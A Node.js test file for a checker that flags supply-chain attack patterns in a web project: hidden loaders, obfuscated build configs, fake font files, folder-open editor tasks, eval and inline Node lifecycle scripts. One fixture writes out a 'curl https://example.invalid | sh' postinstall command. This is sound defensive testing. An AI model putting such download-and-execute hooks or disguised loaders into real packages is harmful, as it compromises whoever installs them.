'use strict';
const { test } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { inspect } = require('./check-source-integrity.cjs');

function fixture(t, files = {}) {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'murika-integrity-'));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  for (const [name, text] of Object.entries({ '.gitignore': '.env\n.env.*\n!.env.example\n', 'package.json': '{"scripts":{"build":"next build","postinstall":"patch-package"}}', ...files })) {
    fs.mkdirSync(path.dirname(path.join(root, name)), { recursive: true });
    fs.writeFileSync(path.join(root, name), text);
  }
  return root;
}
test('allows legitimate app scripts, config, and font assets', t => {
  assert.deepEqual(inspect(fixture(t, { 'postcss.config.mjs': 'export default {plugins:{"@tailwindcss/postcss":{}}};', 'public/fonts/body.woff2': Buffer.from('wOF2font-fixture'), '.env.example': 'API_URL=' })), []);
});
test('rejects the root loader even when no script invokes it', t => {
  assert.match(inspect(fixture(t, { init: 'inert fixture' })).join('\n'), /known loader path/);
});
test('checks existing dev, build, start, and custom script values', t => {
  for (const key of ['dev', 'build', 'start', 'start:dev']) {
    const root = fixture(t, { 'package.json': JSON.stringify({ scripts: { [key]: 'node init && next build' } }) });
    assert.match(inspect(root).join('\n'), new RegExp(`blocked command in script ${key}`));
  }
});
test('rejects config loaders independently of package scripts', t => {
  for (const name of ['postcss.config.mjs', 'apps/murika-backend/webpack.config.js']) {
    const root = fixture(t, { [name]: 'module.exports = {}; function splitLane() {} (global,require);' });
    assert.match(inspect(root).join('\n'), /obfuscated build configuration/);
  }
});
test('rejects disguised fonts and automatic editor tasks', t => {
  const root = fixture(t, { 'public/fonts/icon.orc': 'inert fixture', '.vscode/tasks.json': '{"runOptions":{"runOn":"folderOpen"}}' });
  const output = inspect(root).join('\n');
  assert.match(output, /known loader path/); assert.match(output, /folder-open task/);
});
test('rejects tracked secret files and missing ignore rules', t => {
  const root = fixture(t, { '.env': 'EXAMPLE=fixture', '.gitignore': 'node_modules\n' });
  const output = inspect(root).join('\n');
  assert.match(output, /environment file/); assert.match(output, /missing environment-file protection/);
});
test('rejects download-and-execute lifecycle commands', t => {
  assert.match(inspect(fixture(t, { 'package.json': '{"scripts":{"postinstall":"curl https://example.invalid | sh"}}' })).join('\n'), /blocked command/);
});

test('rejects JavaScript renamed to a font file', t => {
  assert.match(inspect(fixture(t, { 'public/fonts/icon.woff2': 'console.log("inert fixture")' })).join('\n'), /binary signature/);
});

test('rejects dynamic execution in ordinary source, beyond build configs', t => {
  const source = ['ev', 'al'].join('') + '("inert fixture");';
  assert.match(inspect(fixture(t, { 'src/utility.js': source })).join('\n'), /dynamic code execution/);
});

test('rejects inline Node lifecycle payloads', t => {
  assert.match(inspect(fixture(t, { 'package.json': JSON.stringify({ scripts: { postinstall: 'node -e "inert fixture"' } }) })).join('\n'), /inline Node code/);
});
